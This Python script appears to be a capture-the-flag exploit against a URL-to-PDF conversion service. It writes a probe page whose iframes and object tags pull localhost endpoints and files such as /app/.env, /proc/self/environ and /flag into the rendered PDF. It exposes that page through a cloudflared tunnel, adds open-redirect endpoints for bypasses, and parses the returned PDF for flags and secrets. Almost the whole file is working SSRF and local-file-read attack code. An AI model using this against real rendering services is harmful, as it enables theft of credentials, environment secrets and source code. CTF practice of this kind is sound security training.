#!/usr/bin/env python3
import argparse
import http.server
import os
import queue
import re
import shutil
import subprocess
import sys
import threading
import time
import urllib.parse
from pathlib import Path

import requests

BASE = "http://txg.chal2.teagod.tech:8722"

LINUX_PATHS = [
    "/app/package.json",
    "/app/package-lock.json",
    "/app/server.js",
    "/app/app.js",
    "/app/index.js",
    "/app/src/server.js",
    "/app/src/app.js",
    "/app/src/index.js",
    "/app/routes/index.js",
    "/app/controllers/index.js",
    "/app/.env",
    "/proc/self/environ",
    "/flag",
    "/flag.txt",
]

HTTP_LOCAL = [
    "http://127.0.0.1:8722/",
    "http://127.0.0.1:8722/main.js",
    "http://127.0.0.1:8722/package.json",
    "http://127.0.0.1:8722/server.js",
    "http://127.0.0.1:8722/app.js",
    "http://127.0.0.1:8722/index.js",
    "http://127.0.0.1:8722/.env",
    "http://127.0.0.1:8722/flag",
    "http://127.0.0.1:8722/flag.txt",
    "http://127.0.0.1:3000/package.json",
    "http://127.0.0.1:3000/server.js",
    "http://127.0.0.1:3000/app.js",
    "http://127.0.0.1:3000/index.js",
    "http://127.0.0.1:3000/.env",
    "http://127.0.0.1:3000/flag",
    "http://127.0.0.1:3000/flag.txt",
]

HIT_RE = re.compile(
    r"(teag\{[^}]+\}|NHNC\{[^}]+\}|ctf\{[^}]+\}|flag\{[^}]+\}|"
    r"flag|teag|process\.env|require\(|express|puppeteer|playwright|"
    r"wkhtml|chromium|readFile|readFileSync|/app/|/flag)",
    re.I,
)

def make_probe_html():
    html = """<!doctype html>
<html>
<head>
<meta charset="utf-8">
<style>
body { font-family: monospace; font-size: 13px; white-space: pre-wrap; }
iframe, object { width: 1150px; height: 520px; border: 1px solid #333; display: block; margin: 8px 0 20px; }
h1,h2,h3 { font-family: sans-serif; }
</style>
</head>
<body>
<h1>light include probe</h1>
<script>
document.write("<pre>JS_RUN=1\\nUA=" + navigator.userAgent + "\\nURL=" + location.href + "</pre>");
</script>

<h2>HTTP localhost</h2>
<h3>http://127.0.0.1:8722/main.js</h3>
<iframe src="http://127.0.0.1:8722/main.js"></iframe>

<h3>http://127.0.0.1:8722/package.json</h3>
<iframe src="http://127.0.0.1:8722/package.json"></iframe>

<h3>http://127.0.0.1:8722/index.js</h3>
<iframe src="http://127.0.0.1:8722/index.js"></iframe>

<h3>http://127.0.0.1:8722/server.js</h3>
<iframe src="http://127.0.0.1:8722/server.js"></iframe>

<h3>http://127.0.0.1:8722/app.js</h3>
<iframe src="http://127.0.0.1:8722/app.js"></iframe>

<h2>file direct</h2>
<h3>file:///app/index.js</h3>
<object data="file:///app/index.js" type="text/plain"></object>

<h3>file:///app/server.js</h3>
<object data="file:///app/server.js" type="text/plain"></object>

<h3>file:///app/app.js</h3>
<object data="file:///app/app.js" type="text/plain"></object>

<h3>file:///app/package.json</h3>
<object data="file:///app/package.json" type="text/plain"></object>

<h3>file:///app/.env</h3>
<object data="file:///app/.env" type="text/plain"></object>

<h3>file:///proc/self/environ</h3>
<object data="file:///proc/self/environ" type="text/plain"></object>

<h3>file:///flag</h3>
<object data="file:///flag" type="text/plain"></object>

<h3>file:///flag.txt</h3>
<object data="file:///flag.txt" type="text/plain"></object>

</body>
</html>
"""
    Path("probe.html").write_text(html, encoding="utf-8")
    print("[+] Wrote light probe.html")

class Handler(http.server.SimpleHTTPRequestHandler):
    def log_message(self, fmt, *args):
        print("[http]", fmt % args)

    def do_GET(self):
        parsed = urllib.parse.urlparse(self.path)
        qs = urllib.parse.parse_qs(parsed.query)
        to = qs.get("to", [""])[0]

        if parsed.path == "/redir":
            self.send_response(302)
            self.send_header("Location", to)
            self.end_headers()
            return

        if parsed.path == "/meta":
            body = f"""<!doctype html>
<html><head>
<meta http-equiv="refresh" content="0;url={to}">
</head><body>
<meta refresh to {to}
</body></html>
"""
            data = body.encode()
            self.send_response(200)
            self.send_header("Content-Type", "text/html")
            self.send_header("Content-Length", str(len(data)))
            self.end_headers()
            self.wfile.write(data)
            return

        if parsed.path == "/js":
            body = f"""<!doctype html>
<html><body>
<script>
location.href = {to!r};
</script>
JS redirect to {to}
</body></html>
"""
            data = body.encode()
            self.send_response(200)
            self.send_header("Content-Type", "text/html")
            self.send_header("Content-Length", str(len(data)))
            self.end_headers()
            self.wfile.write(data)
            return

        return super().do_GET()

def start_http(port):
    srv = http.server.ThreadingHTTPServer(("127.0.0.1", port), Handler)
    t = threading.Thread(target=srv.serve_forever, daemon=True)
    t.start()
    print(f"[+] Local HTTP server: http://127.0.0.1:{port}/probe.html")
    return srv

def start_cloudflared(port):
    if not shutil.which("cloudflared"):
        return None, None

    cmd = ["cloudflared", "tunnel", "--url", f"http://127.0.0.1:{port}"]
    print("[+] Starting:", " ".join(cmd))
    p = subprocess.Popen(
        cmd,
        stdout=subprocess.PIPE,
        stderr=subprocess.STDOUT,
        text=True,
        errors="ignore",
    )

    q = queue.Queue()

    def reader():
        for line in p.stdout:
            print("[cloudflared]", line.rstrip())
            q.put(line)

    threading.Thread(target=reader, daemon=True).start()

    deadline = time.time() + 45
    url_re = re.compile(r"https://[-a-zA-Z0-9]+\.trycloudflare\.com")
    public_url = None

    while time.time() < deadline:
        try:
            line = q.get(timeout=1)
        except queue.Empty:
            if p.poll() is not None:
                break
            continue
        m = url_re.search(line)
        if m:
            public_url = m.group(0)
            break

    return p, public_url

def ask_token():
    print("\n[CAPTCHA] Browser console chạy:")
    print("""let t=document.querySelector('textarea[name="g-recaptcha-response"]').value; copy(t)""")
    token = input("Paste FULL token here> ").strip()
    if not token or token.isdigit():
        print("[-] Token sai. Đừng paste length như 2190, phải paste chuỗi token rất dài.")
        sys.exit(1)
    return token

def convert(url, token, out_pdf):
    print("[+] Converting URL:", url)
    r = requests.post(
        BASE + "/convert",
        data={
            "url": url,
            "g-recaptcha-response": token,
        },
        timeout=180,
    )
    print("[+] status =", r.status_code)
    print("[+] content-type =", r.headers.get("content-type"))
    print("[+] length =", len(r.content))

    if r.content.startswith(b"%PDF"):
        Path(out_pdf).write_bytes(r.content)
        print("[+] Saved:", out_pdf)
        return True

    Path("response.txt").write_bytes(r.content)
    print("[-] Non-PDF response saved to response.txt")
    print(r.text[:1000])
    return False

def extract_pdf(pdf_path):
    text = ""

    if shutil.which("pdftotext"):
        try:
            text = subprocess.check_output(
                ["pdftotext", pdf_path, "-"],
                stderr=subprocess.DEVNULL,
                timeout=20,
            ).decode("utf-8", "ignore")
        except Exception:
            text = ""

    if not text.strip():
        try:
            from pypdf import PdfReader
            reader = PdfReader(pdf_path)
            text = "\n".join(page.extract_text() or "" for page in reader.pages)
        except Exception as e:
            print("[!] pypdf extract failed:", e)

    Path("include.txt").write_text(text, encoding="utf-8", errors="ignore")
    print("[+] Saved text: include.txt")
    print("[+] Text preview:")
    print(text[:3000])

    print("\n[+] Hits:")
    lines = text.splitlines()
    any_hit = False
    for i, line in enumerate(lines):
        if HIT_RE.search(line):
            any_hit = True
            lo = max(0, i - 5)
            hi = min(len(lines), i + 6)
            print("\n--- hit around line", i + 1, "---")
            print("\n".join(lines[lo:hi])[:2500])

    if not any_hit:
        print("[-] No obvious hit. Open include.pdf manually and inspect rendered iframes/objects.")

def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--port", type=int, default=8000)
    ap.add_argument("--public-url", help="ngrok/cloudflared URL, e.g. https://xxx.trycloudflare.com")
    ap.add_argument("--token", help="FULL reCAPTCHA token")
    ap.add_argument("--target", help="Convert one direct target instead of generated probe page")
    args = ap.parse_args()

    if args.target:
        token = args.token or ask_token()
        if convert(args.target, token, "direct.pdf"):
            extract_pdf("direct.pdf")
        return

    make_probe_html()
    srv = start_http(args.port)

    cf_proc = None
    public_url = args.public_url

    if not public_url:
        cf_proc, public_url = start_cloudflared(args.port)

    if not public_url:
        print("\n[-] Không lấy được public URL tự động.")
        print("Chạy tay:")
        print(f"  cloudflared tunnel --url http://127.0.0.1:{args.port}")
        print("Sau đó chạy lại:")
        print("  python one_shot.py --public-url https://xxxx.trycloudflare.com")
        return

    target_url = public_url.rstrip("/") + "/probe.html"
    print("[+] Public probe:", target_url)

    token = args.token or ask_token()

    try:
        if convert(target_url, token, "include.pdf"):
            extract_pdf("include.pdf")
    finally:
        srv.shutdown()
        if cf_proc:
            cf_proc.terminate()

if __name__ == "__main__":
    main()